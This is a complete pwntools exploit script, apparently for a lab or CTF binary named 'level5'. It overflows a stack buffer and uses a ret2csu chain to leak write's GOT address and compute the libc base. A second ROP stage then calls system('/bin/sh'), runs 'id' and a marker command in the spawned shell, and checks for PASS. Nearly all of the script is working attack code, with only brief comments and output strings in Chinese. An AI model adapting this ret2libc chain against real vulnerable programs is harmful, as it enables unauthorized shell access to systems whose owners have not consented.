#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, ROP, asm, context, log, p64, process

context(arch="amd64", os="linux", log_level="info")

BIN = "/root/lab2/work/level5/level5"
LIBC = "/lib/x86_64-linux-gnu/libc.so.6"
OFFSET = 128 + 8

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)

write_got = elf.got["write"]
main = elf.symbols["main"]
CSU_POP = 0x40061A
CSU_CALL = 0x400600


def csu_leak_block() -> bytes:
    return b"".join(
        [
            p64(CSU_POP), p64(0), p64(1),
            p64(write_got), p64(8), p64(write_got), p64(1),
            p64(CSU_CALL), b"\x00" * 0x38,
        ]
    )


p = process(BIN)
p.recvuntil(b"Hello, World\n")

payload1 = b"A" * OFFSET + csu_leak_block() + p64(main)
p.send(payload1)
write_addr = int.from_bytes(p.recvn(8), "little")
base = write_addr - libc.symbols["write"]
log.success(f"write={write_addr:#x}  libc base={base:#x}")

pop_rdi = base + next(libc.search(asm("pop rdi; ret"), executable=True))
ret_gadget = base + next(libc.search(b"\xc3", executable=True))
system = base + libc.symbols["system"]
binsh = base + next(libc.search(b"/bin/sh\x00"))
log.info(f"pop rdi={pop_rdi:#x}  system={system:#x}  binsh={binsh:#x}")

p.recvuntil(b"Hello, World\n")
payload2 = (
    b"B" * OFFSET
    + p64(ret_gadget)  # 对齐用
    + p64(pop_rdi)
    + p64(binsh)
    + p64(system)
    + p64(main)
)
p.send(payload2)

p.sendline(b"echo LIBCGADGET_PWNED_$((6*7))")
p.sendline(b"id")
p.sendline(b"exit")
out = p.recvall(timeout=5)
p.close()

text = out.decode("utf-8", "replace")
print(text)
ok = "LIBCGADGET_PWNED_42" in text
print("\n==== 结论 ====")
print(f"libc gadget 方案拿到 shell : {ok}")
print(f"阶段1 载荷 {len(payload1)} 字节，阶段2 载荷 {len(payload2)} 字节")
print("RESULT: PASS" if ok else "RESULT: FAIL")
sys.exit(0 if ok else 1)
